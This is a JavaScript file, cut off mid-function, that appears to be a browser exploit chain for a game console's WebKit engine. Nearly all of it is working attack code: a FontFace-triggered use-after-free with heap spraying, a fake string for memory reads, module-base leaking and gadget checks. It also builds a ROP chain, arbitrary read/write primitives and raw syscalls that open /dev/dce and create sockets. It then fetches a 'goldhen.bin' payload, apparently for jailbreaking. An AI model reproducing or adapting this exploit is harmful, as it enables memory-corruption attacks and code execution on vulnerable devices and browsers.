
var __PMAP={"X1408S-IFRAME":2,"X1408S-FONT":4,"X1408S-FACE2":6,"X1408S-S1":8,"X1408S-HIT":9,"X1408S-WARM":10,"X1408S-FREED":11,"X1408S-STR":12,"X1408S-ACC":13,"X1408S-VT":14,"X1408S-VTAB":15,"X1408S-SLOTS":16,"X1408S-CANDS":17,"X1408S-FOUND":18,"X1408S-BASE64":19,"X1408S-VER":20,"X1408S-PRE":21,"X1408S-CF":22,"X1408S-PTR":23,"X1408S-PATCH1":24,"X1408S-API":25,"X1408S-TEST":26,"X1408S-GOLDFETCH":30,"X1408S-DCE-OPEN":32,"X1408S-DCE-CREATE":33,"X1408S-DCE-DELETE":34,"X1408S-START":36,"X1408S-WENTER":38,"X1408S-G-T0":40,"X1408S-WORKER-SPAWNED":42,"X1408S-WORKER-PING":44,"X1408S-WORKER-INIT":46,"X1408S-MC-ENUM":48,"X1408S-SCANSOCK":50,"X1408S-SKIP":51,"X1408S-SCAN":52,"X1408S-WORKER-D":54,"X1408S-WORKER-WALK0":55,"X1408S-WORKER-WALK1":56,"X1408S-WORKER-SETUP":57,"X1408S-WORKER-ARW":58,"X1408S-R9":59,"X1408S-G5A":60,"X1408S-SCAN4":61,"X1408S-RIG":64,"X1408S-W1-READY":66,"X1408S-INIT":67,"X1408S-RIG-WALK":68,"X1408S-RIG-ARW":69,"X1408S-W2-READY":72,"X1408S-PSPAWN-DONE":78,"X1408S-MC-FOUND":82,"X1408S-PARKSREADY":86,"X1408S-PARKS":90,"X1408S-SETUP":93,"X1408S-WIN":96,"X1408S-CHAIN":97,"X1408S-DONE":100,"X1408S-RETRY":0,"X1408S-NOWIN":0};
var __lastP=-1;
function plog(tag, detail){ try{ var m=document.getElementById("msg"); var p=__PMAP[tag]; if(p===undefined) return; if(p===0){ __lastP=0; var f=document.getElementById("fill"); if(f) f.style.width="0%"; if(m && (tag==="X1408S-RETRY" || tag==="X1408S-NOWIN")){ m.textContent="Retry..."; m.style.display="block"; } return; } if(p<=__lastP) return; __lastP=p; var f=document.getElementById("fill"); if(f) f.style.width=p+"%"; if(p>=100 && m){ m.style.display="none"; } }catch(e){} }
function hx(u8,off,n){ var s=""; for(var i=0;i<n&&off+i<u8.length;i++){ var b=u8[off+i]; s+=(b<16?"0":"")+b.toString(16); } return s; }
var ctx=null, armed=false, pool=[], fam="", fired=0, mode=0, craftT=0n, craftCap=1;
var srcView=null;
function swarm(){
  for(var s=11;s<=15;s++){ ctx.font=s+"px "+fam; ctx.measureText("a"); var cnt=(s===15?128:64); for(var k=0;k<cnt;k++){ var ab=new ArrayBuffer(896); if(mode===2){ var v=new DataView(ab); v.setBigUint64(192,craftT,true); v.setUint32(200,craftCap,true); v.setUint32(204,0,true);} pool.push(ab); } }
}
function installThen(proto){ Object.defineProperty(proto,"then",{configurable:true,get:function(){ fired++; if(!armed) return undefined; armed=false; try{swarm();}catch(e){plog("X1408S-SWARM-ERR",String(e));} return undefined; }}); }
installThen(FontFace.prototype);
function newFamilyIn(win,doc,tag){ var f=tag+"_"+Date.now()+"_"+fired; var face=new win.FontFace(f,"local(Helvetica)"); void face.loaded; doc.fonts.add(face); fam=f; ctx=doc.createElement("canvas").getContext("2d"); pool=[]; armed=true; ctx.font="10px "+f; ctx.measureText("a"); }
function run(){
  try{
    var L=850;
    var ifr=document.createElement("iframe"); ifr.style.display="none"; document.body.appendChild(ifr);
    var iw=ifr.contentWindow; var idoc=ifr.contentDocument||iw.document;
    if(iw && iw.FontFace) installThen(iw.FontFace.prototype);
    plog("X1408S-IFRAME","iw="+(!!iw)+" idoc="+(!!idoc));
        var fontAb=null;
    try{ var fx=new XMLHttpRequest(); fx.open("GET","f.ttf",false); fx.responseType="arraybuffer"; fx.send(); if(fx.response) fontAb=fx.response; }catch(e){ plog("X1408S-FX1",String(e)); }
    if(!fontAb){
      try{ var fy=new XMLHttpRequest(); fy.open("GET","f.ttf",false); fy.overrideMimeType("text/plain; charset=x-user-defined"); fy.send(); var rt=fy.responseText; var fb=new Uint8Array(rt.length); for(var fi=0;fi<rt.length;fi++) fb[fi]=rt.charCodeAt(fi)&0xff; fontAb=fb.buffer; }catch(e2){ plog("X1408S-FX2",String(e2)); }
    }
    if(fontAb){ srcView=new Uint8Array(fontAb); plog("X1408S-FONT","len="+srcView.length); } else { plog("X1408S-FONT","FAIL"); }
    var fam2="Z"+Date.now(); var face2=new window.FontFace(fam2, srcView); document.fonts.add(face2); plog("X1408S-FACE2","fam2="+fam2);
    mode=1; newFamilyIn(window,document,"S1");

    var hit=null;
    for(var n=0;n<pool.length&&!hit;n++){ var v=new DataView(pool[n]); for(var i=0;i<8;i++){ var R=88+104*i; if(R+32<=896&&v.getBigUint64(R+8,true)===0x0000000100000001n){ var self=v.getBigUint64(R,true); var acc=v.getBigUint64(R+24,true); hit={ab:pool[n],base:self-BigInt(R+16),acc:acc,n:n}; break; } } }
    if(!hit){ plog("X1408S-S1","MISS fired="+fired); return; }
    var B=hit.base; var Bbig=B; var stale=hit.ab; var u8=new Uint8Array(stale); var dv=new DataView(stale);
    plog("X1408S-S1","B=0x"+B.toString(16)+" acc=0x"+hit.acc.toString(16));
    var ctx1=ctx, fam1=fam;
    plog("X1408S-HIT","n="+hit.n+" poolLen="+pool.length);
    try{ var w0=ctx1.measureText("\u03A9").width; plog("X1408S-WARM","w="+w0); }catch(e){ plog("X1408S-WARMERR",String(e)); }
    craftT=B; craftCap=2; mode=2; newFamilyIn(iw,idoc,"S2");
    pool=[];
    plog("X1408S-FREED","h0="+hx(u8,0,24));
    function checkB(){ var len=dv.getUint32(4,true), ptr=dv.getBigUint64(8,true); return (len>=800 && len<=900 && ptr===B+20n && u8[20]===0x42); }
    var owner=null, ownerName="", ownerLen=0;
    for(var rep=0; rep<128 && !owner; rep++){
      var s="B".repeat(L);
      if(checkB()){ owner=s; ownerName="REPEAT"; ownerLen=dv.getUint32(4,true); break; }
      s=null;
    }
    if(!owner){
      var en="B".padEnd(L,"B");
      if(checkB()){ owner=en; ownerName="PADEND"; ownerLen=dv.getUint32(4,true); }
    }
    if(!owner){ plog("X1408S-MISS","last="+hx(u8,0,48)); return; }
    plog("X1408S-STR","name="+ownerName+" len="+ownerLen+" h="+hx(u8,0,40));
    function rawRead(addr, n){
      dv.setUint32(4, n+8, true);
      dv.setBigUint64(8, addr, true);
      var o=""; for(var i=0;i<n;i++){ var c=owner.charCodeAt(i)&0xff; o+=(c<16?"0":"")+c.toString(16); }
      return o;
    }
    var raw=rawRead(hit.acc, 64);
    plog("X1408S-ACC","raw="+raw);
    var shift=-1, vt=0n;
    for(var sh=0; sh<8; sh++){
      var val=0n;
      for(var j2=7;j2>=0;j2--){ val=(val<<8n)|BigInt(parseInt(raw.substr((sh+j2)*2,2),16)); }
      if((val & 7n)===0n && val>=0x800000000n && val<0x900000000n){ shift=sh; vt=val; break; }
    }
    plog("X1408S-VT","shift="+shift+" vt=0x"+vt.toString(16));
    if(shift<0) return;
    var shft=shift;
    function memRead(addr, n){
      dv.setUint32(4, n+8, true);
      dv.setBigUint64(8, addr, true);
      var o=""; for(var i=0;i<n;i++){ var c=owner.charCodeAt(i+shft)&0xff; o+=(c<16?"0":"")+c.toString(16); }
      return o;
    }
    var vraw=memRead(vt, 96);
    plog("X1408S-VTAB","vraw="+vraw);
    var slots=[];
    for(var si=0;si<12;si++){ var off=si*16, q=0n; for(var b=7;b>=0;b--){ q=(q<<8n)|BigInt(parseInt(vraw.substr(off+b*2,2),16)); } slots.push(q); }
    plog("X1408S-SLOTS","s0=0x"+slots[0].toString(16)+" s1=0x"+slots[1].toString(16)+" s2=0x"+slots[2].toString(16)+" s3=0x"+slots[3].toString(16));
    dv.setUint32(4,L,true); dv.setBigUint64(8,B+20n,true);
    var textMem=0x3ad0460n, relroLo=0x3ad4000n, relroHi=0x3ad4000n+0x2233b0n;
    var mod=vt & 0x3fffn;
    var nz=[]; for(var si2=0; si2<slots.length; si2++){ if(slots[si2]!==0n) nz.push(slots[si2]); }
    var mn=0xffffffffffffffffn, mx=0n; for(var si3=0;si3<nz.length;si3++){ if(nz[si3]<mn) mn=nz[si3]; if(nz[si3]>mx) mx=nz[si3]; }
    var startSig="554889e541574156415541545350488d";
    var cands=[]; var maxRva=0x3cf73b0n;
    for(var rva=mod; rva<maxRva; rva+=0x4000n){
      var inRange=(rva<textMem)||(rva>=relroLo && rva<relroHi);
      if(!inRange) continue;
      var base=vt-rva;
      if(base<=mn && base>=mx-textMem) cands.push(base);
    }
    plog("X1408S-CANDS","mod=0x"+mod.toString(16)+" n="+cands.length);
    var hitBase=0n;
    for(var ci=0; ci<cands.length; ci++){
      var b=cands[ci];
      var h=memRead(b,32);
      if(h.indexOf(startSig)===0){ hitBase=b; break; }
    }
    plog("X1408S-FOUND","base=0x"+hitBase.toString(16));
    if(hitBase===0n){ plog("X1408S-NOMATCH","scanned="+cands.length); return; }
    plog("X1408S-BASE64","b="+memRead(hitBase,64));
    var bse=hitBase;
    var T=hit.acc+0x40n;
    // small local scan for all CSSFontAccessor objects (same vtable)
    var vtb=[]; for(var k=0;k<8;k++) vtb.push(Number((vt>>BigInt(8*k))&0xffn));
    var v0=vtb[0],v1=vtb[1],v2=vtb[2],v3=vtb[3],v4=vtb[4],v5=vtb[5],v6=vtb[6],v7=vtb[7];
    var hs=hit.acc-0x3000n, he=hit.acc+0x3000n;
    if(hs<0x200000000n) hs=0x200000000n;
    var cands=[]; var scanAddr=hs; var CH=768, STEP=760;
    while(scanAddr+BigInt(CH)<=he){
      dv.setUint32(4, CH+8, true); dv.setBigUint64(8, scanAddr, true);
      for(var o=0;o<STEP;o+=8){
        if(((owner.charCodeAt(o)&0xff)!==v0)||((owner.charCodeAt(o+1)&0xff)!==v1)||((owner.charCodeAt(o+2)&0xff)!==v2)||((owner.charCodeAt(o+3)&0xff)!==v3)||((owner.charCodeAt(o+4)&0xff)!==v4)||((owner.charCodeAt(o+5)&0xff)!==v5)||((owner.charCodeAt(o+6)&0xff)!==v6)||((owner.charCodeAt(o+7)&0xff)!==v7)) continue;
        var a=scanAddr+BigInt(o);
        if(cands.length<64) cands.push(a);
      }
      scanAddr+=BigInt(STEP);
    }
    var hasAcc=false; for(var ci0=0;ci0<cands.length;ci0++){ if(cands[ci0]===hit.acc) hasAcc=true; }
    if(!hasAcc) cands.push(hit.acc);
    var candStr=[]; for(var ci1=0;ci1<cands.length;ci1++) candStr.push("0x"+cands[ci1].toString(16));
    plog("X1408S-CANDS","n="+cands.length+" "+candStr.join(","));
    // verify gadgets
    var ver="";
    ver+="G1v="+memRead(bse+0x3d3den,8)+" ";
    ver+="GpreC="+memRead(bse+0x5bc81an,8)+" ";
    ver+="Gpost2="+memRead(bse+0x24e7756n,8)+" ";
    ver+="G0="+memRead(bse+0xc97433n,8)+" ";
    ver+="G3="+memRead(bse+0x2b1ae12n,8)+" ";
    ver+="MRDI="+memRead(bse+0x2b1b02en,8)+" ";
    ver+="ADD16="+memRead(bse+0x3fda37n,8)+" ";
    ver+="WR="+memRead(bse+0x7f65n,8)+" ";
    ver+="XOR="+memRead(bse+0x5f54n,8)+" ";
    ver+="JRCX="+memRead(bse+0x9c133n,8);
    plog("X1408S-VER",ver);
    var marker=0x1122334455667788n;
    T=B+0x280n;
    var V=B+0x40n;
    var pay=new Uint8Array(256); var pdv=new DataView(pay.buffer);
    pdv.setBigUint64(0x00,V,true);
    pdv.setBigUint64(0x10,B+0x80n,true);
    var rop=[
      bse+0x2ec83n, B+0x378n,
      bse+0x13e4bn, marker,
      bse+0x7f65n,
      bse+0x13e4bn, bse+0x2b1b02en,
      bse+0xf7adn, B+0xf0n,
      bse+0x2ec83n, B+0x180n,
      bse+0xc97433n,
      bse+0x5f54n,
      bse+0x9c133n
    ];
    for(var ri=0;ri<rop.length;ri++) dv.setBigUint64(0x280+ri*8, rop[ri], true);
    dv.setBigUint64(0x48, B-0x9be8n, true);
    dv.setBigUint64(0x50, bse+0xc97433n, true);
    dv.setBigUint64(0x58, bse+0x3d3den, true);
    dv.setBigUint64(0x80, B+0x200n, true);
    dv.setBigUint64(0x88, B+0xC0n, true);
    dv.setBigUint64(0xC0, 0n, true);
    dv.setBigUint64(0xD0, bse+0x24e7756n, true);
    dv.setBigUint64(0x198, bse+0x3fda37n, true);
    dv.setBigUint64(0x200, bse+0xc97433n, true);
    dv.setBigUint64(0x208, T, true);
    dv.setBigUint64(0x210, bse+0x2b1b02en, true);
    dv.setBigUint64(0x218, bse+0x2b1ae12n, true);
    dv.setBigUint64(0x228, bse+0x5bc81an, true);
    dv.setUint32(4,L,true); dv.setBigUint64(8,B+20n,true);
    var keep=new Array(1024);
    var trace=[];
    var pages=[1,2,4,5,6,7,8,9,10,11,12,13];
    plog("X1408S-PRE","B=0x"+B.toString(16)+" acc=0x"+hit.acc.toString(16)+" base=0x"+bse.toString(16)+" T=0x"+T.toString(16)+" nCands="+cands.length);
    var kp=0; var hitMark=false;
    for(var fi=0; fi<cands.length; fi++){
      craftT=cands[fi]; craftCap=2; mode=2; newFamilyIn(iw,idoc,"S3_"+fi); pool=[];
      for(var sj=0; sj<64; sj++){ var sab=new ArrayBuffer(256); new Uint8Array(sab).set(pay); new DataView(sab).setBigUint64(0x20, 0x4B00000000000000n+BigInt(kp), true); keep[kp++]=sab; }
      var pg=pages[fi%pages.length];
      var cp=pg*256+0x41;
      try{ var w=ctx1.measureText(String.fromCharCode(cp)).width; trace.push(fi+":"+w); }catch(e){ trace.push(fi+":ERR"); }
      if(dv.getBigUint64(0x378,true)===marker){ hitMark=true; break; }
    }
    function readMem(addr,n){
      dv.setUint32(4,n+8,true); dv.setBigUint64(8,addr,true);
      var out=""; for(var ri2=0; ri2<n; ri2++){ var cc=owner.charCodeAt(ri2+shft)&0xff; out+=(cc<16?"0":"")+cc.toString(16); }
      return out;
    }
    function write64(addr,val,pg){
      var chain=[
        bse+0x2ec83n, addr,
        bse+0x13e4bn, val,
        bse+0x7f65n,
        bse+0x13e4bn, bse+0x2b1b02en,
        bse+0xf7adn, B+0xf0n,
        bse+0x2ec83n, B+0x180n,
        bse+0xc97433n,
        bse+0x5f54n,
        bse+0x9c133n
      ];
      for(var ci3=0; ci3<chain.length; ci3++) dv.setBigUint64(0x280+ci3*8, chain[ci3], true);
      var cp=pg*256+0x41;
      ctx1.measureText(String.fromCharCode(cp));
    }
    var readBase="";
    var cssFace=0n;
    function pq(hex,q){ var v=0n; for(var k=7;k>=0;k--) v=(v<<8n)|BigInt(parseInt(hex.substr(q*16+k*2,2),16)); return v; }
    function isHeap(v){ return v>=0x200100000n && v<0x202000000n && (v & 7n)===0n; }
    function isMod(v){ return v>=0x800000000n && v<0x870000000n; }
    if(hitMark){
      readBase=readMem(bse,16);
      for(var k=7;k>=0;k--) cssFace=(cssFace<<8n)|BigInt(parseInt(raw.substr(64+k*2,2),16));
      var q1=readMem(cssFace,256);
      plog("X1408S-CF","addr=0x"+cssFace.toString(16)+" d="+q1);
      var ff=0n, ffOff=-1, weakP=0n;
      var seen={}; var pc=0;
      for(var q=0;q<32 && pc<16;q++){
        var p=pq(q1,q);
        if(!isHeap(p) || seen[""+p]) continue;
        seen[""+p]=1;
        var d=readMem(p,32);
        plog("X1408S-PTR","off=0x"+(q*8).toString(16)+" p=0x"+p.toString(16)+" d="+d);
        var w1=pq(d,1);
        if(ff===0n && isHeap(w1)){
          var d2=readMem(w1,32);
          var w0=pq(d2,0);
          if(isMod(w0)){ ff=w1; ffOff=q*8; weakP=p; plog("X1408S-FOUND","off=0x"+ffOff.toString(16)+" weak=0x"+p.toString(16)+" ff=0x"+ff.toString(16)+" vt=0x"+w0.toString(16)+" d="+d2); }
        }
        pc++;
      }
      var cellA=0n, cellB=0n;
      if(ff!==0n){
        var f1=readMem(ff,64);
        var p18=pq(f1,3);
        if(isHeap(p18)){
          var pr=readMem(p18,128);
          var dp=pq(pr,7);
          if(isHeap(dp)){
            var dd=readMem(dp,64);
            var qs3=[3,4];
            for(var qi=0;qi<qs3.length;qi++){
              var w=pq(dd,qs3[qi]);
              if(!isHeap(w)) continue;
              var wd=readMem(w,24);
              var cell=pq(wd,0);
              if(cell>=0x100000000n && cell<0x202000000n && (cell&7n)===0n){
                if(qi===0) cellA=cell; else cellB=cell;
                var cd=readMem(cell,64);
                plog("X1408S-JS","field="+qs3[qi]+" cell=0x"+cell.toString(16)+" d="+cd);
              }
            }
          }
        }
      }
      var winHex=readMem(hit.acc+0x20n,8);
      var winVal=0n; for(var wk=7;wk>=0;wk--) winVal=(winVal<<8n)|BigInt(parseInt(winHex.substr(wk*2,2),16));
      plog("X1408S-WIN","acc=0x"+hit.acc.toString(16)+" id=0x"+winVal.toString(16));
      var mcl=pq(q1,11);
      var viewPtr=0n, baseAddr=0n, byteLen=0n, bufferPtr=0n, cfpFound=0n;
      if(isHeap(mcl)){
        var mclD=readMem(mcl,128);
        var seenImpl={};
        for(var mi=0; mi<16 && bufferPtr===0n; mi++){
          var impl=pq(mclD,mi);
          if(!isHeap(impl) || seenImpl[""+impl]) continue;
          seenImpl[""+impl]=1;
          var cp=pq(readMem(impl,32),1);
          if(!isHeap(cp)) continue;
          var cd=readMem(cp,256);
          var seenQ={};
          for(var qi2=0; qi2<32 && bufferPtr===0n; qi2++){
            var qv=pq(cd,qi2);
            if(!isHeap(qv) || seenQ[""+qv]) continue;
            seenQ[""+qv]=1;
            var qd=readMem(qv,64);
            if(pq(qd,0)===cssFace || pq(qd,1)===cssFace){
              for(var fi2=0; fi2<8 && bufferPtr===0n; fi2++){
                var cfp=pq(qd,fi2);
                if(!isHeap(cfp) || cfp===cssFace) continue;
                var cf2d=readMem(cfp,256);
                var svp2=pq(cf2d,9);
                if(!isHeap(svp2)) continue;
                var so2=pq(readMem(svp2,16),0);
                if(!isHeap(so2)) continue;
                var sd3=readMem(so2,256);
                if(!isMod(pq(sd3,0))) continue;
                var vp=pq(sd3,6);
                if(!isHeap(vp)) continue;
                var vd=readMem(vp,0x30);
                var bl=pq(vd,2), ba=pq(vd,3), bp=pq(vd,4);
                if(!isHeap(ba) || !isHeap(bp) || bl===0n) continue;
                viewPtr=vp; baseAddr=ba; byteLen=bl; bufferPtr=bp; cfpFound=cfp;
              }
            }
          }
        }
      }
      plog("X1408S-CHAIN","cf2=0x"+cfpFound.toString(16)+" view=0x"+viewPtr.toString(16)+" base=0x"+baseAddr.toString(16)+" len="+byteLen.toString()+" buf=0x"+bufferPtr.toString(16));
      if(bufferPtr!==0n){
        var bufferD=readMem(bufferPtr,128);
        plog("X1408S-BUF","d="+bufferD);
        var dataOff=-1, sizeOff=-1;
        for(var bi=0; bi<16; bi++){ var bv=pq(bufferD,bi); if(bv===baseAddr && dataOff<0) dataOff=bi*8; if(bv===byteLen && dataOff>=0 && sizeOff<0) sizeOff=bi*8; }
        plog("X1408S-OFF","dataOff=0x"+dataOff.toString(16)+" sizeOff=0x"+sizeOff.toString(16));
        if(dataOff>=0 && sizeOff>=0){
          write64(bufferPtr+BigInt(dataOff), 0x200000000n, 20);
          write64(bufferPtr+BigInt(sizeOff), 0x100000000n, 21);
          plog("X1408S-PATCH1","ok");
          try{
            var heapBase=0x200000000n;
            var big=new DataView(srcView.buffer);
            var bufField=bufferPtr+BigInt(dataOff);
            var RW={ base:0n, view:null,
              setWindow:function(base){ var nb=base & ~0xffffffffn; if(nb===this.base && this.view) return this; big.setBigUint64(Number(bufField-heapBase), nb, true); this.view=new DataView(srcView.buffer); this.base=nb; return this; },
              _o:function(addr){ this.setWindow(addr); return Number(addr-this.base); },
              read8:function(addr){ var o=this._o(addr); return this.view.getUint8(o); },
              read16:function(addr){ var o=this._o(addr); return this.view.getUint16(o,true); },
              read32:function(addr){ var o=this._o(addr); return this.view.getUint32(o,true); },
              read64:function(addr){ var o=this._o(addr); return this.view.getBigUint64(o,true); },
              write8:function(addr,v){ var o=this._o(addr); this.view.setUint8(o,v&0xff); },
              write16:function(addr,v){ var o=this._o(addr); this.view.setUint16(o,v&0xffff,true); },
              write32:function(addr,v){ var o=this._o(addr); this.view.setUint32(o,v>>>0,true); },
              write64:function(addr,v){ var o=this._o(addr); this.view.setBigUint64(o,BigInt(v),true); },
              readBytes:function(addr,n){ var out=new Uint8Array(n); for(var i=0;i<n;i++){ out[i]=this.read8(addr+BigInt(i)); } return out; },
              writeBytes:function(addr,arr){ for(var i=0;i<arr.length;i++){ this.write8(addr+BigInt(i),arr[i]); } }
            };
            RW.setWindow(heapBase);
            var tAddr=B+0x300n;
            RW.write64(tAddr, 0xCAFEBABEDEADBEEFn);
            var t1=RW.read64(tAddr).toString(16);
            var t2=RW.read32(cssFace).toString(16);
            var sb=RW.readBytes(bse,16); var sigHex=""; for(var si=0;si<sb.length;si++){ sigHex+=(sb[si]<16?"0":"")+sb[si].toString(16); }
            RW.write64(tAddr, 0x0102030405060708n);
            var t4=RW.read64(tAddr).toString(16);
            var sb2=RW.readBytes(bse,4); var sig2Hex=""; for(var si2=0;si2<sb2.length;si2++){ sig2Hex+=(sb2[si2]<16?"0":"")+sb2[si2].toString(16); }
            plog("X1408S-API","bigLen="+big.byteLength+" base=0x"+RW.base.toString(16));
            plog("X1408S-TEST","hew="+t1+" refc="+t2+" mod="+sigHex+" hew2="+t4+" mod2="+sig2Hex);
            window.RW=RW; window.RW_READY=true;
            try{ var gx=new XMLHttpRequest(); gx.open("GET","./goldhen.bin?v="+Date.now(),false); gx.overrideMimeType("text/plain; charset=x-user-defined"); gx.send(null); var gt=gx.responseText; var gb=new Uint8Array(gt.length); for(var gi=0;gi<gt.length;gi++) gb[gi]=gt.charCodeAt(gi)&0xff; window.__GOLDBIN=gb; plog("X1408S-GOLDFETCH","len="+gb.length+" h="+Array.prototype.slice.call(gb,0,8).join(",")); }catch(e){ window.__GOLDBIN=null; plog("X1408S-GOLDFETCHERR",String(e)); }
            var SYSOFF={1:432,2:2240,3:2176,4:-32,5:128,6:7472,7:4768,10:1952,12:-1984,15:4480,20:4736,23:-512,24:7408,25:-1056,27:7824,28:5952,29:2640,30:4320,31:6576,32:368,33:-704,34:1888,35:1536,36:3648,37:6080,39:-416,41:720,42:288,43:-960,44:3200,47:-800,49:5616,50:2336,53:192,54:5888,55:4256,56:1664,59:816,65:7024,73:-1952,74:0,75:1408,78:4128,79:5216,80:-1824,83:688,86:3232,89:560,90:3984,92:-672,93:5184,95:4832,96:256,97:5984,98:-768,99:5312,100:-864,101:3264,102:-1728,104:6800,105:-1120,106:7056,113:6176,114:-480,116:-896,117:-256,118:-1536,120:3456,121:2736,122:3392,124:2992,125:-1888,126:4576,127:4160,128:2144,131:3424,133:4960,134:3360,135:2448,136:2208,137:2576,138:6928,140:2896,141:1696,147:2928,165:5856,182:1760,183:592,188:1376,189:1792,190:-448,191:7568,192:7376,194:4512,195:3328,196:7792,202:1632,203:7600,204:1248,206:1600,209:5120,232:1216,233:-64,234:3616,235:2512,236:-1344,237:7984,238:-128,239:7184,240:7120,251:953,253:6768,272:2960,289:1344,290:2048,310:-224,315:656,324:7088,325:7856,327:-576,328:4352,329:6736,330:4032,331:3520,332:784,333:7696,334:6704,340:-736,341:4608,343:5392,345:6864,346:3920,362:6144,363:2608,379:1152,392:7280,393:-320,397:-96,400:7728,401:-288,402:624,403:3712,404:5088,405:2672,406:7152,407:3136,408:2864,416:7216,417:3168,421:3060,422:4896,423:-1088,429:5552,430:-1664,431:848,432:-992,433:6608,434:3856,435:7440,441:-1920,442:-1856,443:-608,444:-192,454:464,455:336,456:3296,464:3552,466:4992,475:1728,476:3024,477:6208,478:5584,479:4928,480:2480,481:3776,482:752,483:1824,486:-160,487:400,488:1056,499:496,522:4640,532:7344,533:7888,534:-1600,535:5424,536:5680,538:-1216,539:-1024,540:5648,541:224,542:-384,543:2272,544:1472,545:4416,546:5152,547:6512,548:32,549:6480,550:-1696,551:4544,552:2384,553:2304,554:160,555:-1440,556:-1312,557:6960,558:1184,559:3584,560:5280,563:-1472,564:3952,565:4864,566:2080,567:4224,572:6832,585:880,586:1920,587:4800,588:-1376,591:-1632,592:6448,593:1440,594:-544,595:1024,596:-1184,598:6112,599:-1280,600:1088,601:3104,602:1504,603:3488,604:1568,605:2832,606:5344,607:5456,608:1120,610:1984,611:4192,612:-1152,613:7536,615:3680,616:2768,617:4384,618:6544,619:6016,620:-1248,622:-1504,623:-1568,624:1312,625:4064,626:7312,627:528,628:96,629:2416,630:7632,632:6048,633:8016,634:6672,635:2544,636:-640,637:912,638:4448,639:6640,640:4288,641:6896,642:4096,643:-1760,646:4672,647:6416,648:-928,649:7664,652:5024,653:3888,654:-1408,655:2016,656:-832,657:7920,658:5488,659:5248,660:3744,661:4704,662:5056,663:2800,664:7760,665:7952,666:7248,667:7504,668:2112,669:1280,670:64,671:5520,672:2704,673:1856,674:-1792,675:-352,676:5920,677:6992};
            var mp=RW.read64(bse+0x3cf58b8n);
            var SCR=hit.acc+0x60n;
            var tailC=[bse+0x2b1b02en, bse+0xf7adn, B+0xf0n, bse+0x2ec83n, B+0x180n, bse+0xc97433n, bse+0x5f54n, bse+0x9c133n];
            function putChain(head){ var ch=head.concat(tailC); for(var ci=0;ci<ch.length;ci++) dv.setBigUint64(0x280+ci*8, ch[ci], true); return ch.length; }
            function trig(pg){ try{ ctx1.measureText(String.fromCharCode(pg*256+0x41)); return "ok"; }catch(e){ return "ERR:"+e; } }
            function doSys(num, a0,a1,a2,a3,a4,pg){
              var off=SYSOFF[num]; if(off===undefined) return "NOOFF";
              var stub=mp+BigInt(off);
              var ch=[bse+0xf7adn,a0,bse+0xbe855n,a1,bse+0x181b00n,a2,bse+0x13e4bn,a3,bse+0x1761991n,a4,bse+0x2ec83n,stub,bse+0x82n,bse+0x181b00n,SCR,bse+0x4826c9n,bse+0x13e4bn];
              putChain(ch); return trig(pg);
            }
            var pg398=22, ourPid=0;
            var P398=baseAddr+0x5000n, U398=baseAddr+0x3000n;
            RW.writeBytes(P398,[47,100,101,118,47,100,99,101,0]); // "/dev/dce"
            doSys(5,P398,2n,0n,0n,0n,pg398++);
            var fd398=RW.read64(SCR);
            plog("X1408S-DCE-OPEN","fd=0x"+fd398.toString(16)+" pg="+pg398);
            if(fd398<0x1000n){
              var z398; for(z398=0;z398<0x60;z398++) RW.write8(U398+BigInt(z398),0);
              RW.write32(U398,0); RW.write32(U398+4n,0x20);
              doSys(54,fd398,0xc0588212n,U398,0n,0n,pg398++);
              plog("X1408S-DCE-CREATE","rv=0x"+RW.read64(SCR).toString(16)+" q8=0x"+RW.read64(U398+8n).toString(16)+" q10=0x"+RW.read64(U398+0x10n).toString(16)+" q18=0x"+RW.read64(U398+0x18n).toString(16)+" pg="+pg398);
              for(z398=0;z398<0x60;z398++) RW.write8(U398+BigInt(z398),0);
              RW.write32(U398,1); RW.write32(U398+4n,0x20);
              doSys(54,fd398,0xc0588212n,U398,0n,0n,pg398++);
              plog("X1408S-DCE-DELETE","rv=0x"+RW.read64(SCR).toString(16)+" pg="+pg398);
            }
            function makeRpc398(w){
              var seq=0, pending={};
              w.onmessage=function(e){
                var d=e.data||{}, s=pending[d.id];
                if(!s) return;
                delete pending[d.id]; clearTimeout(s.timer);
                if(d.type==="err") s.reject(new Error(String(d.value)));
                else s.resolve(d.value);
              };
              w.onerror=function(e){ plog("X1408S-WORKER-ONERROR",(e&&e.message)?e.message:String(e)); };
              return function(name){
                var args=Array.prototype.slice.call(arguments,1);
                return new Promise(function(resolve,reject){
                  var id=seq++, timer=setTimeout(function(){ delete pending[id]; reject(new Error("timeout "+name)); },20000);
                  pending[id]={resolve:resolve,reject:reject,timer:timer};
                  w.postMessage({id:id,name:name,args:args});
                });
              };
            }
            var cachedMapped=null;
            var scanTxFd=0n, scanRxFd=0n;
            var scanDrain=baseAddr+0x6000n;
            function ensureScanSock(){
              if(scanTxFd>0n) return true;
              var SA=baseAddr+0x5200n;
              for(var si=0;si<16;si++) RW.write8(SA+BigInt(si),0);
              RW.write8(SA,16); RW.write8(SA+1n,2); RW.write8(SA+2n,0x87); RW.write8(SA+3n,0x07);
              RW.write8(SA+4n,127); RW.write8(SA+7n,1);
              doSys(97,2n,2n,0n,0n,0n,22); var rx=RW.read64(SCR);
              doSys(104,rx,SA,16n,0n,0n,22); var brv=RW.read64(SCR);
              doSys(97,2n,2n,0n,0n,0n,22); var tx=RW.read64(SCR);
              doSys(98,tx,SA,16n,0n,0n,22); var crv=RW.read64(SCR);
              var TB=baseAddr+0x5300n; RW.write64(TB,0x1122334455667788n);
              doSys(4,tx,TB,8n,0n,0n,22); var wrv=RW.read64(SCR);
              plog("X1408S-SCANSOCK","rx=0x"+rx.toString(16)+" brv=0x"+brv.toString(16)+" tx=0x"+tx.toString(16)+" crv=0x"+crv.toString(16)+" wrv=0x"+wrv.toString(16));
              if(rx>0n && tx>0n && brv===0n && crv===0n && wrv===8n){ scanTxFd=tx; scanRxFd=rx; doSys(3,rx,scanDrain,16n,0n,0n,22); RW.read64(SCR); return true; }
              return false;
            }
            function findMarkerD398(ma, sentLo, sentHi){
              var VEC=baseAddr+0x3000n;
              var base=0x200000000n, end=0x203000000n;
              var PAGE=0x4000n;
              var mapped=null;
              if(!mapped){
                mapped=[];
                var probes=0, rvbad=0;
                for(var pg=0x200000000n; pg<0x207000000n; pg+=0x4000n){
                  RW.write64(VEC,0); RW.write64(VEC+8n,0);
                  doSys(78,pg,0x4000n,VEC,0n,0n,22);
                  if(RW.read64(SCR)===0n){
                    if(RW.read8(VEC)&1) mapped.push(pg);
                  } else rvbad++;
                  probes++;
                  if((probes%512)===0) plog("X1408S-MCP","i="+probes+" pg=0x"+pg.toString(16)+" m="+mapped.length+" bad="+rvbad);
                }
                cachedMapped=mapped;
